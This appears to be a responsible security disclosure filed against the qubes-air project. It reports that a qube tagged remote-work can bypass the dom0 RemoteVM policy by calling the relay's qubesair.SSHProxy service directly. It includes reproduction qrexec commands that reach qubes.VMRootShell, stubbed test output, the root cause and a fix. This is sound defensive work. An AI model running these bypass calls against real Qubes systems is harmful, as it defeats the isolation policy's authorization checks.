Title: A remote-work qube can skip the RemoteVM policy by calling the relay directly [sec:low]

A local qube tagged for remote work can call the relay's SSH transport service itself and name any RemoteVM and any service in the argument. dom0 allows that call without a prompt.

Security grounds: a compromised local qube tagged `remote-work` controls the target and service of its own qrexec calls. A direct call to `qubesair.SSHProxy` on the relay gets it around the file's rules for RemoteVMs: the `ask` for `qubesair.Exec` and `qubesair.Deploy`, and the deny for every other service. The file calls itself "唯一可信授权决策点 = 本地 dom0 (即本文件)" [the only trusted authorization decision point is the local dom0, that is, this file] ([line 22](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L22)). Only installs that use this file and the SSH transport are affected. The readme says that the script which installs it is no longer the install path, and the SSH policy from qubes-salt-config has no such rule. Shown: on Qubes OS 4.3.2 the two calls below reached the relay's SSH transport, which built the `ssh` command for the named RemoteVM and service. A stub stood in for `ssh`, so nothing ran on a remote host. A remote Qubes host would still apply its own policy to the forwarded call.

Setup: qubes-air `0fc61e9` (v0.2.3), `qubes-core-qrexec` 4.3.15, a caller `work` tagged `remote-work`, and a relay qube `relay` with this repository's `relay/transport/qubesair.SSHProxy`. The run made these calls in `work`:

```
qrexec-client-vm relay qubesair.SSHProxy+remote-dev1+qubesair.Exec </dev/null
qrexec-client-vm relay qubesair.SSHProxy+remote-dev2+qubes.VMRootShell </dev/null
```

Expected: `Request refused` for both, because `qubesair.Exec` addressed to a RemoteVM asks first and `qubes.VMRootShell` is denied. The run printed (`SSH_PROXY_REACHED` is the stub's output):

```
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Exec
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Exec
EXIT=0
qubesair.SSHProxy: 转发: source=work target=remote-dev2(remote=dev2) service=qubes.VMRootShell
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev2 qrexec-client-vm --source-qube=work dev2 qubes.VMRootShell
EXIT=0
```

With line 68 removed from the test policy, both calls printed `Request refused` (exit 126), and `qubesair.Ping` addressed to `remote-dev1` still reached the transport.

Cause: [line 68](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L68) allows `@tag:remote-work` to call `qubesair.SSHProxy` on `@tag:relay`. The file assumes that dom0 checks the rewritten call a second time ([lines 27-33](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L27-L33)), and its note `[C1]` marks that as unconfirmed ([lines 153-154](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L153-L154)). qrexec 4.3 asks the policy once and then runs the rewritten service on the relay, so only a direct call ever matches line 68. The qubes-salt-config issue has the qrexec references: SIBLING_URL

Fix: delete line 68 and the comments about a second layer (lines 27-33 and 62-65), close `[C1]`, and update `docs/grpc-transport-design.md:158-160`, which cites line 68. qrexec 4.3.15's parser, run on this file, refuses both direct calls without line 68. `docs/security-controls.md:641` leaves open whether `qubesair.SSHProxy` is deleted or hardened. Do you plan to keep the SSH transport? If it stays, we can open a PR for line 68 with a policy test.

Calls, policies and all three runs: PROOF_URL

<details>
<summary>Qubes OS 4.3.2: two direct calls reach the relay's SSH transport with line 68, are refused without it, and reach it again when the line is back</summary>

The calls, in `work`:

```text
work$ qrexec-client-vm remote-dev1 qubesair.Ping </dev/null
work$ qrexec-client-vm relay qubesair.SSHProxy+remote-dev1+qubesair.Exec </dev/null
work$ qrexec-client-vm relay qubesair.SSHProxy+remote-dev2+qubes.VMRootShell </dev/null
```

Their output in the three runs:

```text
================ RUN 1: STOCK POLICY ================
--- Legit RemoteVM Ping via SSHProxy ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Ping+
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Ping+
EXIT=0
--- DIRECT SSHProxy -> ask-gated Exec directly on relay (30-qubes-air.policy) ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Exec
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Exec
EXIT=0
--- DIRECT SSHProxy -> untagged dev2 VMRootShell directly on relay (30-qubes-air.policy) ---
qubesair.SSHProxy: 转发: source=work target=remote-dev2(remote=dev2) service=qubes.VMRootShell
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev2 qrexec-client-vm --source-qube=work dev2 qubes.VMRootShell
EXIT=0

================ RUN 2: POLICY WITHOUT THE DIRECT ALLOW LINES ================
--- Legit RemoteVM Ping via SSHProxy ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Ping+
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Ping+
EXIT=0
--- DIRECT SSHProxy -> ask-gated Exec directly on relay (30-qubes-air.policy) ---
Request refused
EXIT=126
--- DIRECT SSHProxy -> untagged dev2 VMRootShell directly on relay (30-qubes-air.policy) ---
Request refused
EXIT=126

================ RUN 3: STOCK POLICY AGAIN ================
--- Legit RemoteVM Ping via SSHProxy ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Ping+
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Ping+
EXIT=0
--- DIRECT SSHProxy -> ask-gated Exec directly on relay (30-qubes-air.policy) ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Exec
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Exec
EXIT=0
--- DIRECT SSHProxy -> untagged dev2 VMRootShell directly on relay (30-qubes-air.policy) ---
qubesair.SSHProxy: 转发: source=work target=remote-dev2(remote=dev2) service=qubes.VMRootShell
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev2 qrexec-client-vm --source-qube=work dev2 qubes.VMRootShell
EXIT=0
```

</details>

Models used: finding by Gemini 4 Neon, verification by Gemini 4 Neon and Claude Fable 5.2, review by Claude Opus 5.5, GPT 6.3 Astra and Gemini 4 Neon, text by Claude Fable 5.2.
Written with AI assistance.
